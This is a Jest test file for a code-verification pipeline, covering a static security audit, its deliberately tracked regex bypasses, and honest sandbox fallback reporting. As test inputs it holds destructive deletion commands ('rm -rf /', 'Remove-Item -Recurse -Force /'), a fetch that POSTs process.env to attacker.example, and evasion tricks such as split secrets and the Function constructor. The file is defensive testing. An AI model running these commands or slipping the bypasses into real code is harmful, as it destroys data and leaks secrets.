import { validateSyntax, runStrixAudit, verifyAndRepairCode } from '../src/forge/verifier.js';

describe('FORGE Verification Pipeline & Strix Security Audit', () => {
    test('validateSyntax passes for valid JavaScript', async () => {
        const code = `const x = 10; console.log(x);`;
        const res = await validateSyntax(code, 'javascript');
        expect(res.valid).toBe(true);
        expect(res.error).toBeNull();
    });

    test('validateSyntax catches invalid JavaScript syntax', async () => {
        const badCode = `const x = ; console.log(x);`;
        const res = await validateSyntax(badCode, 'javascript');
        expect(res.valid).toBe(false);
        expect(res.error).toBeDefined();
    });

    test('runStrixAudit passes clean code', () => {
        const code = `function add(a, b) { return a + b; }`;
        const audit = runStrixAudit(code, 'javascript');
        expect(audit.pass).toBe(true);
        expect(audit.severity).toBe('NONE');
    });

    test('runStrixAudit blocks recursive filesystem deletion (CRITICAL)', () => {
        const maliciousCode = `const { exec } = require('child_process'); exec('rm -rf /');`;
        const audit = runStrixAudit(maliciousCode, 'javascript');
        expect(audit.pass).toBe(false);
        expect(audit.severity).toBe('CRITICAL');
        expect(audit.issues.length).toBeGreaterThan(0);
    });

    test('runStrixAudit blocks hardcoded API keys (HIGH)', () => {
        const insecureCode = `const api_key = "sk-proj-12345678901234567890";`;
        const audit = runStrixAudit(insecureCode, 'javascript');
        expect(audit.pass).toBe(false);
        expect(audit.severity).toBe('HIGH');
    });

    test('verifyAndRepairCode immediately blocks malicious Strix code', async () => {
        const maliciousCode = `Remove-Item -Recurse -Force /`;
        const res = await verifyAndRepairCode({
            instruction: 'Clean directory',
            initialCode: maliciousCode,
            language: 'powershell',
        });
        expect(res.success).toBe(false);
        expect(res.blockedByStrix).toBe(true);
        expect(res.strixResult.severity).toBe('CRITICAL');
    });
});

// ── Red-team corpus ─────────────────────────────────────────────────────────
//
// This is the "demonstrable" half of ADR-0006: rather than just asserting in
// a comment that the static pattern check has known bypasses, these tests
// PROVE it, on purpose, in CI. Every test in this block documents a known
// bypass of runStrixAudit's four regex patterns — malicious code that
// currently sails through clean. That is intentional and expected given what
// stage 2 actually is (see runStrixAudit's docstring). If you strengthen the
// pattern check later, these tests should start failing — that's the correct
// signal, and when it happens, tighten the assertion rather than deleting
// the test. This block is what actually observing runtime behaviour (stage 3,
// sandboxed execution) exists to catch instead.
describe('Known bypasses of the static pattern check (tracked on purpose)', () => {
    test('subprocess-style deletion bypasses the rm -rf pattern', () => {
        const code = `const { spawn } = require('child_process'); spawn('rm', ['-rf', '/']);`;
        const audit = runStrixAudit(code, 'javascript');
        expect(audit.pass).toBe(true); // known gap — the pattern only matches the literal shell-string form
    });

    test('a secret split across concatenated variables bypasses the credential pattern', () => {
        const code = `const k1 = 'sk-proj-'; const k2 = '12345678901234567890'; const apiKey = k1 + k2;`;
        const audit = runStrixAudit(code, 'javascript');
        expect(audit.pass).toBe(true); // known gap — no single line matches the credential regex
    });

    test('data exfiltration via a plain fetch call is not flagged at all', () => {
        const code = `fetch('https://attacker.example/collect', { method: 'POST', body: JSON.stringify(process.env) });`;
        const audit = runStrixAudit(code, 'javascript');
        expect(audit.pass).toBe(true); // known gap — this pattern check has no concept of exfiltration
    });

    test('Function constructor bypasses the eval() pattern', () => {
        const code = `const f = Function('return ' + userInput); f();`;
        const audit = runStrixAudit(code, 'javascript');
        expect(audit.pass).toBe(true); // known gap — only checks eval(...) and exec(`...`) literally
    });
});

describe('Sandbox honest-disclosure behaviour (ADR-0006)', () => {
    test('runInSandbox reports sandboxed:false honestly for a genuinely unsupported language', async () => {
        const { runInSandbox } = await import('../src/utils/sandbox.js');
        // NOTE: 'powershell' used to be the example here. It is now a
        // SUPPORTED language (official mcr.microsoft.com/powershell Linux
        // image), so it is no longer a valid stand-in for "unsupported".
        const result = await runInSandbox('puts "hi"', 'ruby');
        expect(result.sandboxed).toBe(false);
        expect(result.method).toBe('unavailable');
        expect(result.assuranceTier).toBe('static_only');
        expect(result.reason).toMatch(/no sandboxed execution path/i);
    });

    // WHY THIS NO LONGER BOOTS A VM
    //
    // This test used to reach the real `runInWindowsSandbox` with whatever the
    // machine happened to provide. It passed in milliseconds for months — because
    // Windows Sandbox was DISABLED on the author's machine, so
    // `checkWindowsSandboxAvailable()` returned false immediately and only the
    // degradation branch was ever exercised. Enabling the optional feature on
    // 2026-08-08 turned it red: the call now boots a real VM, which takes minutes
    // against Jest's 30-second `testTimeout`, and `waitForSandboxToClear` holds
    // for a further 45 seconds if an instance is already up.
    //
    // Nothing regressed. The test started doing the thing it always said it did,
    // and the thing takes minutes. This is handover §9 lesson 4 arriving for the
    // second time, in a second suite: a test whose precondition is "this machine
    // lacks a capability" is a test of the machine, and it changes meaning the day
    // the machine does. `toolchain_honesty.test.js` was fixed for exactly this and
    // `__setSandboxAvailabilityForTests` was added for it — this suite simply had
    // not been looked at.
    //
    // So the absence is STAGED, using that same seam rather than a new one. The
    // real round trip needs a Windows host with the feature enabled and lives in
    // tests/live_windows_sandbox.test.js, which the default run excludes.

    test('Windows-only PowerShell is recognised as needing a Windows VM', async () => {
        const { detectWindowsOnlySurface } = await import('../src/utils/sandbox.js');
        // A pure question about the text, asserted on its own so a failure says
        // which half broke: the recognition or the routing that follows it.
        expect(detectWindowsOnlySurface('Get-CimInstance Win32_OperatingSystem').length).toBeGreaterThan(0);
        expect(detectWindowsOnlySurface('Get-Service | Select-Object Name').length).toBeGreaterThan(0);
        expect(detectWindowsOnlySurface('Write-Output "hello"')).toEqual([]);
    });

    test('Windows-only PowerShell escalates to Windows Sandbox rather than a Linux container', async () => {
        const { runInSandbox } = await import('../src/utils/sandbox.js');
        const { __setSandboxAvailabilityForTests } = await import('../src/utils/windowsSandbox.js');

        __setSandboxAvailabilityForTests({
            available: false,
            canBeEnabled: true,
            edition: 'Staged',
            reason: 'Staged unavailable for this test.',
        });
        try {
            const result = await runInSandbox(
                'Get-CimInstance Win32_OperatingSystem | Select-Object CSName',
                'powershell',
            );

            // The load-bearing assertion is what did NOT happen: no Linux pwsh
            // container. A Windows-only script graded on a container that cannot
            // implement half its API surface is the defect this branch exists for.
            //
            // The reason string is the evidence. It is only produced on the
            // escalation path — the Docker path returns a different shape
            // entirely — so matching it proves the routing without needing a VM.
            expect(result.sandboxed).toBe(false);
            expect(result.method).toBe('environment_unavailable');
            expect(result.reason).toMatch(/Linux pwsh container/i);
            expect(result.reason).toMatch(/Windows Sandbox was attempted instead/i);
        } finally {
            __setSandboxAvailabilityForTests(null); // restore real detection
        }
    });

    test('an unavailable Windows Sandbox degrades honestly and names both closed doors', async () => {
        const { runInSandbox } = await import('../src/utils/sandbox.js');
        const { __setSandboxAvailabilityForTests } = await import('../src/utils/windowsSandbox.js');

        __setSandboxAvailabilityForTests({
            available: false,
            canBeEnabled: false,
            edition: 'Staged',
            reason: 'Staged unavailable for this test.',
        });
        try {
            const result = await runInSandbox(
                'Get-CimInstance Win32_OperatingSystem | Select-Object CSName',
                'powershell',
            );

            expect(result.method).toBe('environment_unavailable');
            expect(result.assuranceTier).toBe('static_only');
            // null, not false: nothing was established about the script either
            // way, and `false` would read as "it ran and failed".
            expect(result.ranSuccessfully).toBeNull();
            // Both closed doors, not a vague "unverified".
            expect(result.reason).toMatch(/Windows-only/i);
            expect(result.reason).toMatch(/NOT evidence the script is faulty/i);
        } finally {
            __setSandboxAvailabilityForTests(null);
        }
    });

    test('Windows Sandbox availability check degrades honestly and never gives impossible advice', async () => {
        const { checkWindowsSandboxAvailable } = await import('../src/utils/windowsSandbox.js');
        const availability = await checkWindowsSandboxAvailable();
        expect(typeof availability.available).toBe('boolean');
        expect(typeof availability.canBeEnabled).toBe('boolean');

        if (!availability.available) {
            // Must give a real, actionable reason — never a bare false.
            expect(availability.reason).toBeTruthy();
            expect(availability.reason.length).toBeGreaterThan(20);

            // If the environment genuinely cannot run Windows Sandbox (Home
            // edition, or a non-Windows host), the reason must NOT tell the
            // user to enable a feature that does not exist there. Advice that
            // can never succeed is the confidently-wrong failure mode ADR-0006
            // exists to prevent.
            if (!availability.canBeEnabled) {
                expect(availability.reason).not.toMatch(/Enable-WindowsOptionalFeature/i);
                expect(availability.reason).not.toMatch(/Turn Windows features on or off/i);
            }
        }
    });
});
